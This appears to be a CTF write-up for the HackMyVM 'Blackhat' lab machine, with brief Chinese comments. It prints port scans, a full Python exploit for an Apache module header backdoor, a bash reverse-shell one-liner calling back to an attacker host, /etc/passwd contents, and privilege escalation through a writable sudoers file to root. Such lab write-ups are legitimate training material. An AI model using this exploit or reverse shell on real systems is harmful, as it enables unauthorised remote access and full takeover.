---
date: 2025-04-08T21:50:59+08:00
title : 'HackMyVM-Blackhat'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -p- 192.168.31.196 -o nmapscan/ports
Starting Nmap 7.95 ( https://nmap.org ) at 2025-04-08 09:50 EDT
Nmap scan report for blackhat (192.168.31.196)
Host is up (0.0038s latency).
Not shown: 65534 closed tcp ports (reset)
PORT   STATE SERVICE
80/tcp open  http
MAC Address: 08:00:27:0A:68:3A (PCS Systemtechnik/Oracle VirtualBox virtual NIC)

$ gobuster dir -u http://192.168.31.196/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt --random-agent -b 401,403,404,500 -x php,html,zip
/index.html           (Status: 200) [Size: 1437]
/phpinfo.php          (Status: 200) [Size: 69636]
```

![截图 1](assets/001.png)

有后门

```text
https://github.com/WangYihang/Apache-HTTP-Server-Module-Backdoor/blob/main/exploit.py

$ cat exp.py
import requests
import sys


def exploit(host, port, command):
    headers = {"Backdoor": command}
    url = f"http://{host}:{port}/"
    response = requests.get(url, headers=headers)
    text = response.text
    print(text)


def main():
    if len(sys.argv) != 3:
        print("Usage : ")
        print("\tpython %s [HOST] [PORT]" % (sys.argv[0]))
        exit(1)
    host = sys.argv[1]
    port = int(sys.argv[2])
    while True:
        command = input("$ ")
        if command == "exit":
            break
        exploit(host, port, command)

if __name__ == "__main__":
    main()

$ python exp.py 192.168.31.196 80
$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

$ bash -c "bash -i >& /dev/tcp/192.168.31.187/1234 0>&1"

(remote) www-data@blackhat:/$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

(remote) www-data@blackhat:/$ cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
systemd-network:x:101:102:systemd Network Management,,,:/run/systemd:/usr/sbin/nologin
systemd-resolve:x:102:103:systemd Resolver,,,:/run/systemd:/usr/sbin/nologin
messagebus:x:103:109::/nonexistent:/usr/sbin/nologin
systemd-timesync:x:104:110:systemd Time Synchronization,,,:/run/systemd:/usr/sbin/nologin
avahi-autoipd:x:105:113:Avahi autoip daemon,,,:/var/lib/avahi-autoipd:/usr/sbin/nologin
sshd:x:106:65534::/run/sshd:/usr/sbin/nologin
systemd-coredump:x:999:999:systemd Core Dumper:/:/usr/sbin/nologin
darkdante:x:1000:1000:,,,:/home/darkdante:/bin/bash

(remote) www-data@blackhat:/$ su darkdante
darkdante@blackhat:/$ id
uid=1000(darkdante) gid=1000(darkdante) groups=1000(darkdante)
```

darkdante 这个没有密码

```text
darkdante@blackhat:~$ cat user.txt
89fac491dc9bdc5fc4e3595dd396fb11

[+] Files with ACLs
[i] https://book.hacktricks.xyz/linux-unix/privilege-escalation#acls
# file: /etc/sudoers
USER   root       r--
user   darkdante  rw-
GROUP  root       r--
mask              rw-
other             ---

darkdante@blackhat:~$ getfacl /etc/sudoers
getfacl: Removing leading '/' from absolute path names
# file: etc/sudoers
# owner: root
# group: root
user::r--
user:darkdante:rw-
group::r--
mask::rw-
other::---

darkdante@blackhat:~$ cat /etc/sudoers
#
# This file MUST be edited with the 'visudo' command as root.
#
# Please consider adding local content in /etc/sudoers.d/ instead of
# directly modifying this file.
#
# See the man page for details on how to write a sudoers file.
#
Defaults        env_reset
Defaults        mail_badpass
Defaults        secure_path="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

# Host alias specification

# User alias specification

# Cmnd alias specification

# User privilege specification
root    ALL=(ALL:ALL) ALL
darkdante ALL=(ALL:ALL) NOPASSWD:ALL
# Allow members of group sudo to execute any command
%sudo   ALL=(ALL:ALL) ALL
# See sudoers(5) for more information on "@include" directives:

@includedir /etc/sudoers.d

darkdante@blackhat:~$ sudo su

root@blackhat:~# cat root.txt
8cc6110bc1a0607015c354a459468442
```
